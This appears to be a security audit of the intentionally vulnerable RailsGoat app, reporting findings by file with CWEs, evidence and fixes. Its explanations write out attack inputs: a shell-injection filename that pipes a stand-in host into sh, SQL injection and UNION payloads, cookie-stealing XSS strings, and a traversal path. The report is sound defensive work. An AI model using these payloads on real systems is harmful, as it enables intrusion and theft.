
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a non-root `USER`, so the application runs as `root` inside the container. If the application is compromised (e.g., via RCE in the Rails app), the attacker gains root privileges within the container, making container escape and privilege escalation easier. Add a dedicated `USER app` directive after installing dependencies.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller explicitly bypasses strong parameters by calling `to_unsafe_h` on `params[:user]` and passes the raw hash to `user.update`. Any authenticated user who can reach this action can submit `user[admin]=true` (or overwrite `email`, password, etc.) to escalate their account to administrator or take over any user.

### [HIGH] Broken access control — admin authorization skipped for admin_id=1 and get_user
- **File**: `app/controllers/admin_controller.rb:3,27,75-77`
- **CWE**: CWE-862
- **Evidence**:
```
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is conditionally skipped whenever `params[:admin_id] == "1"`, and is never run at all for `get_user`. Any non-privileged user can access `update_user`/`delete_user`/`analytics` etc. simply by appending `?admin_id=1` to the request (the value isn't validated against real authorization state), or read any user's data via `get_user`. This also chains with the mass assignment flaw to give unauthenticated-of-role attackers full admin compromise.

### [HIGH] SQL injection via attacker-controlled column list in analytics
- **File**: `app/controllers/admin_controller.rb:13,17,70-72`
- **CWE**: CWE-89
- **Evidence**:
```
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The SELECT field list is built by joining attacker-controlled hash keys from `params[:field]` and passed into `Analytics.hits_by_ip`, which (in this codebase) interpolates `fields` directly into the SQL `SELECT` clause. An attacker can supply `?field[1 FROM analytics; --]=x` (or a UNION/subquery payload) to inject arbitrary SQL, exfiltrate or modify database contents.

_No other vulnerabilities found._

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Arbitrary class instantiation via constantize leading to unauthorized data access
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: The user-controlled `class` parameter is converted to a constant with `constantize`, allowing an attacker to instantiate any Ruby/Rails class. Combined with `skip_before_action :authenticated` (line 3), this endpoint bypasses authentication entirely: an attacker can send `?class=User` to dump arbitrary user records (`model.all.to_json` at line 18), including password digests and tokens, or access any model (`ApiKey`, `AdminUser`, etc.). Unintended classes can also trigger exceptions or sensitive object behavior.

### [HIGH] Authentication bypassed for all mobile endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: Skipping the authentication filter exposes every action in this controller to unauthenticated users. Combined with the dynamic model lookup, anyone on the internet can enumerate and exfiltrate the full contents of any model in the application without credentials.

### [LOW] Mobile check based solely on spoofable User-Agent
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-290
- **Evidence**:
```
request.user_agent =~ /ios|android/i
```
- **Explanation**: Access control relies on a client-supplied `User-Agent` header, which any attacker can trivially set to `ios` or `android` to pass the `mobile_request?` gate. This makes the header-based restriction an ineffective access control (also note `mobile_request?` returns a boolean but is used as `before_action` without halting, so it never actually blocks anything).

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so no CSRF token verification occurs on any state-changing request. An attacker can craft a cross-site form/POST that performs actions as an authenticated victim (e.g., changing data, escalating state), since the browser will send session cookies and the auth token cookie automatically.

### [MEDIUM] Authentication via predictable/persisted cookie auth token without rotation or secure attributes
- **File**: `app/controllers/application_controller.rb:18-22`
- **CWE**: CWE-522 / CWE-613
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
User.find_by(id: session[:user_id].to_s)
```
- **Explanation**: The primary authentication lookup is a static `auth_token` cookie with no expiry, rotation, or revocation logic. If an attacker steals or guesses the token (tokens are often sequential/static), they get permanent access until manually changed, bypassing session management entirely. The fallback to `session[:user_id]` also means any tampered session containing a user id authenticates if the session store is weak.

### [LOW] Open redirect via user-controlled `url` parameter
- **File**: `app/controllers/application_controller.rb:26-27`
- **CWE**: CWE-601
- **Evidence**:
```
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: `request.fullpath` (fully attacker-controllable via URL/query string) is passed as the `url` parameter to `root_url`. If the destination handler trusts this `url` param for a post-login redirect, an attacker can craft a link such that a victim is redirected to an attacker-controlled site after login (phishing/credential capture).

### [MEDIUM] Broken access control — administrative check does not deny access
- **File**: `app/controllers/application_controller.rb:34-38`
- **CWE**: CWE-862
- **Evidence**:
```
if !is_admin?
 redirect_to root_url
end
```
- **Explanation**: The `administrative` filter only redirects but does not halt the request (`redirect_to` does not stop execution). Without a `return` or the filter returning false, the admin action's code still executes, so non-admin users can trigger privileged operations despite the redirect.

### [MEDIUM] Reflected user input in analytics without sanitization / unsanitized CSS helper
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper (line 4) but performs no sanitization — it returns input unchanged. Any view using it to render user-supplied CSS/fonts will inject arbitrary CSS/script content, enabling XSS (CSS injection can exfiltrate data via `url()` or execute in some contexts).

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation via unwhitelisted constantize
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: An attacker fully controls `params[:type]`, which is passed to `constantize`, instantiating any class in the loaded application with an attacker-supplied argument. This can be used to instantiate dangerous classes (e.g., `File`, `Dir`, `IO`, or other classes whose constructor/initializers perform file reads, network calls, or code execution) to read arbitrary files or trigger destructive behavior.

### [HIGH] Path traversal / arbitrary file read in download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used directly as the file path passed to `send_file` with no sanitization or directory restriction. An attacker can supply `name=../../config/database.yml` (or any absolute path) to download arbitrary files from the server, including source code, configuration files, and secrets (e.g., `config/master.key`, database credentials). There is also no authorization check that the downloaded file belongs to the current user.

_No other vulnerabilities found._

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled data with Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is Base64-decoded and passed to `Marshal.load` on an unauthenticated route (`skip_before_action :authenticated`). An attacker can craft a Marshal payload that executes arbitrary Ruby code during deserialization (RCE via gadget chains), or simply deserialize a `User` object with a chosen `id`/`email`, which is then saved with an attacker-set password on line 9–10, resetting any account without a token. Full application compromise.

### [HIGH] Predictable, non-expiring password reset tokens (MD5 of email + user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user ID plus the unsalted MD5 of the user's email — both values are guessable or computable by an attacker (email addresses are often known/enumerable; IDs are sequential). Anyone can forge a valid token via `confirm_token` and reset any user's password. Additionally, tokens never expire and are not single-use. Use a cryptographically random token (e.g., `SecureRandom.hex`), hashed at rest, with expiry.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into a flash message and marked `html_safe`, bypassing Rails' output escaping. A victim clicking a link like `/password_resets/send_forgot_password?email=<script>...</script>` has arbitrary JavaScript executed in their session context (session hijacking, CSRF).

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:29-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The success and error branches differ when the email doesn't exist (`@user` is nil), letting an attacker enumerate registered email addresses. Render an identical generic message regardless of account existence.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control — deletion of arbitrary Pay records without ownership check
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639
- **Evidence**:
```
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by `params[:id]` with no verification that it belongs to `current_user`. Any authenticated user can delete any other user's direct-deposit/pay record by iterating IDs (IDOR).

### [HIGH] Decryption oracle — arbitrary ciphertext decryption with no authorization
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-639 (also CWE-327 related)
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
```
- **Explanation**: The endpoint decrypts any attacker-supplied value and returns the plaintext. An attacker who obtains encrypted bank account numbers (e.g., from another user's data via IDOR or a leak) can decrypt them at will. There is no ownership check tying the ciphertext to `current_user`, turning the endpoint into a decryption oracle for sensitive PII.

### [LOW] Mass assignment of user-supplied financial fields without strong params
- **File**: `app/controllers/pay_controller.rb:9-14`
- **CWE**: CWE-915
- **Evidence**:
```
pay = Pay.new(
  bank_account_num: params[:bank_account_num],
  bank_routing_num: params[:bank_routing_num],
  percent_of_deposit: params[:dd_percent],
  user_id: current_user.id
)
```
- **Explanation**: Raw `params` are passed straight into the model with no whitelist/permit and no validation of input (e.g., `bank_account_num` type/format). If the model exposes additional writable attributes or the controller evolves, this pattern permits mass assignment; at minimum it stores unvalidated banking data.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via unvalidated `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken from user input and passed directly to `redirect_to` after successful login. An attacker can craft a phishing link such as `https://vulnerable-app/sessions/new?url=https://evil.example.com` that victims believe is a legitimate login link. After the victim authenticates, they are silently redirected to the attacker-controlled site, enabling credible phishing (the victim just entered credentials on the real site) and malware delivery. It should be restricted to relative paths (e.g., `path.start_with?("/") && !path.start_with?("//")`).

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic-backtracking regex in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:57-61`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity) / CWE-400 (Uncontrolled Resource Consumption)
- **Evidence**:
```
username = params[:username]
# EXTREMELY VULNERABLE: Nested quantifiers (a+)+
username_pattern = /^(a+)+$/
is_valid = username =~ username_pattern
```
- **Explanation**: The endpoint is reachable without authentication (`skip_before_action :authenticated`, line 4) and applies a regex with nested quantifiers `(a+)+` to attacker-controlled input. A payload like `username=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX` triggers exponential backtracking, pinning a Ruby thread (MRI GVL) per request. Sending a handful of concurrent requests exhausts server workers and causes denial of service. `Regexp::TimeoutError` (1s in Rails 8) caps a single match but still allows each request to burn 1s of CPU, enabling trivial resource-exhaustion at scale.

### [MEDIUM] ReDoS via complex email regex in `redos_email`
- **File**: `app/controllers/tutorials_controller.rb:23-27`
- **CWE**: CWE-1333 / CWE-400
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
is_valid = email =~ email_pattern
```
- **Explanation**: This unauthenticated endpoint applies a regex with alternation and nested quantifiers over attacker input. Input such as a long sequence matching `[a-zA-Z0-9\-]+\.` without a valid TLD terminator (e.g., `a@a.a.a.a.a.….a.a.a!`) causes severe backtracking, consuming CPU per request (up to the 1s regex timeout in Rails 8). Repeated unauthenticated requests enable a low-bandwidth denial-of-service against the application.

### [LOW] Authentication bypass on tutorial endpoints via `skip_before_action :authenticated`
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the CPU-intensive ReDoS endpoints, are exposed to unauthenticated users. This removes any access-control barrier an attacker would otherwise face when launching the resource-exhaustion attacks above, lowering the cost of exploitation.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw `params[:user][:id]` value is interpolated directly into the SQL WHERE clause. An attacker (even unauthenticated on some setups, or any authenticated user) can send `id: "' OR 1=1 --"` or a UNION-based payload (e.g. `id: "' UNION SELECT id,email,... FROM users --"`) to bypass the lookup and retrieve or target arbitrary records, escalating to full database data exfiltration depending on the DB adapter and error rendering.

### [HIGH] Broken access control — any user can update any account
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639 (and CWE-284)
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
if user
  user.update(user_params_without_password)
```
- **Explanation**: There is no check that the record being updated belongs to `current_user`. Any authenticated user can submit another user's `id` and modify that account's email, name, or password (the `update` action isn't restricted beyond `authenticated`). Impact: full account takeover of other users, including administrative accounts.

### [HIGH] Mass assignment of `admin` attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` flag is explicitly permitted on user-controlled parameters in `update` (and everything is permitted in `create` via `permit!` at line 50, allowing the same during registration). An attacker can send `user[admin]=true` to grant themselves administrator privileges. Combined with the missing ownership check above, any authenticated user can self-escalate to admin.

### [MEDIUM] Password change without verifying current password
- **File**: `app/controllers/users_controller.rb:33-34`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password is changed based only on knowledge of the target user's `id`, with no verification of the current password or re-authentication. Combined with the broken access control above, an attacker who knows a victim's user ID can set a new password and take over the account with no proof of identity.

## app/controllers/work_info_controller.rb

### [HIGH] Broken access control / IDOR on user work info
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
```
- **Explanation**: The controller loads any user record based on the attacker-controlled `user_id` parameter without verifying that the authenticated user is authorized to view it (no ownership check or authorization framework call). Any logged-in user can iterate over `user_id` values to view other users' work information; only nonexistent users and admins are blocked, which actually confirms existence of admin accounts. Impact: unauthorized disclosure of other users' personal/employment data (IDOR).

## app/models/benefits.rb

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` comes from the client and can contain `../` sequences (e.g. `../../config/initializers/evil.rb`). The file is written with no basename sanitization, allowing an attacker to overwrite arbitrary files writable by the app process anywhere on the filesystem, potentially leading to remote code execution.

### [HIGH] OS command injection in backup via `system`
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is interpolated into a shell command string executed via `system` (which uses a shell). A crafted filename such as `x; curl http://evil.sh | sh; #` yields arbitrary command execution as the application user.

### [LOW] Unvalidated backup flag compared against string literal
- **File**: `app/models/benefits.rb:10`
- **CWE**: CWE-805 (type confusion / loose comparison)
- **Evidence**:
```
make_backup(file, data_path, full_file_name) if backup == "true"
```
- **Explanation**: The `backup` parameter is compared as a raw string, so callers passing `true` (boolean) never trigger backup, and behavior silently depends on caller-provided string formatting. This is a logic weakness rather than directly exploitable; reported as low severity.

Note: files are also written under `public/`, making uploaded content directly web-accessible (potential stored payload hosting / RCE via combined traversal write to public), covered by the path traversal finding.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916
- **Evidence**:
```ruby
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests, and `authenticate` (line 45) compares with `Digest::MD5.hexdigest(password)`. Unsalted MD5 is trivially crackable via rainbow tables and GPU brute force; any database leak exposes nearly all user passwords. Use bcrypt/Argon2 with per-user salts. The minimum 6-character password length (line 7) compounds the impact.

### [LOW] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```ruby
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: `authenticate` raises a distinct error when the email does not exist versus "Incorrect Password!" for a valid account, allowing attackers to enumerate registered email addresses through the login response.

## app/models/work_info.rb

### [HIGH] Hardcoded encryption key (hardcoded secret)
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-798
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key is a globally defined constant (`KEY`) rather than a per-deployment secret or per-user key. Anyone with access to the codebase/config (or an attacker who leaks it via an error message, repository, or another vulnerability) can decrypt every user's SSN. `KEY` must be loaded from a secure secret manager and not committed with the source.

### [MEDIUM] Use of unauthenticated AES-CBC without MAC (padding oracle / tampering)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: `aes-256-cbc` is used without any message authentication (no HMAC/GCM). If an attacker can submit chosen ciphertexts and observe decryption behavior (error vs. success, timing, or the `OpenSSL::Cipher#final` padding failure), padding-oracle attacks can recover plaintext or forge ciphertexts that decrypt to attacker-chosen SSN values. Use AES-GCM or encrypt-then-MAC.

### [MEDIUM] Plaintext SSN storage due to disabled encryption hook
- **File**: `app/models/work_info.rb:5` (and `:17-18`)
- **CWE**: CWE-312
- **Evidence**:
```
#before_save :encrypt_ssn

...
self.encrypted_ssn = aes.update(self.SSN) + aes.final
self.SSN = nil
```
- **Explanation**: The `before_save :encrypt_ssn` callback is commented out, so the `encrypt_ssn` method is never invoked on save. SSNs supplied through `self.SSN` are persisted in the database in cleartext while code (e.g., `last_four`/`decrypt_ssn`) still treats `encrypted_ssn` as the storage column. A database compromise or SQL injection elsewhere exposes all users' SSNs directly. Re-enable the callback or encrypt via an `encrypts`/`attr_encrypted` mechanism.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Reflected/Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied (set at signup or via account settings). Calling `.html_safe` bypasses Rails' output escaping, so any HTML/JavaScript stored in `first_name` is rendered raw in every page using this header. An attacker can register/sign up with `first_name` such as `<img src=x onerror=alert(document.cookie)>` (or `<script>` payload depending on context) to execute JavaScript in the session of any user viewing the page — and if an admin views it, this enables session hijacking/cookie theft and actions performed as the admin (stored XSS). The fix is to remove `.html_safe` and let ERB escape the value.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The value taken from the URL fragment (`location.hash`) is decoded and concatenated directly into `document.write`, so it is inserted into the DOM as raw HTML without any sanitization. An attacker crafts a link such as `https://example.com/sessions/new#x=<img src=x onerror=alert(document.cookie)>` (or a script payload) and sends it to a victim. Since the URL fragment is never sent to the server, this XSS bypasses server-side protections and executes in the context of the application origin, allowing session/cookie theft, credential capture on the login page (e.g., keylogging the password field), or phishing content injection.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets (salt and IV) in source code
- **File**: `config/initializers/constants.rb`:2
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A salt used for access tokens and an initialization vector for encryption are hardcoded in the repository. Anyone with access to the source (leaked repo, former employee, public exposure) can forge access tokens and decrypt/encrypt data using the known IV. Salts should be random per user/token and IVs should be randomly generated per encryption operation; secrets should be managed via environment variables or a secrets manager (e.g., Rails credentials). Additionally, a fixed IV with a symmetric cipher (e.g., AES-CBC) breaks semantic security, enabling pattern analysis and chosen-plaintext attacks.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A constant secret key is hardcoded in source control for all non-production environments. Anyone with access to the public repository can recover this key and use it to forge or decrypt anything it protects (e.g., signed cookies or tokens derived from `KEY`). Additionally, in production the `if Rails.env.production?` branch defines no key at all, so `KEY` is undefined/nil in production — an insecure configuration that can cause crypto operations to fail or fall back to insecure defaults. The key should be supplied via environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [HIGH] Session cookie without HttpOnly flag enables theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly marked `httponly: false`, so client-side JavaScript can read it. Any XSS vulnerability (even a minor one) allows an attacker to steal the `_railsgoat_session` cookie via `document.cookie` and hijack the user's authenticated session. Since Rails cookie stores contain the full signed/encrypted session data, theft leads directly to session hijacking. The flag should be removed (HttpOnly is the default) so the cookie is inaccessible to JavaScript.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated base image with known vulnerabilities (Ruby 2.6.5 EOL)
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The image is pinned to Ruby 2.6.5 (released late 2019, EOL since April 2022) and the `debian:buster`-based layer it derives from. This version receives no security patches and carries numerous known CVEs in Ruby itself (e.g., CVE-2021-41817, CVE-2022-28739) as well as in the unpatched system packages (`nodejs`, `libpq-dev`) installed without upgrade. An attacker can exploit known, publicly documented vulnerabilities in the runtime or system libraries to compromise the container. Additionally, `apt-get update`/`install` is run without `--no-install-recommends` or pinned versions, so builds pull whatever package versions are current in the (unmaintained) buster repos, making the resulting image non-reproducible and unpatchable. Remedy: rebuild on a supported, slim Ruby image with updated packages.
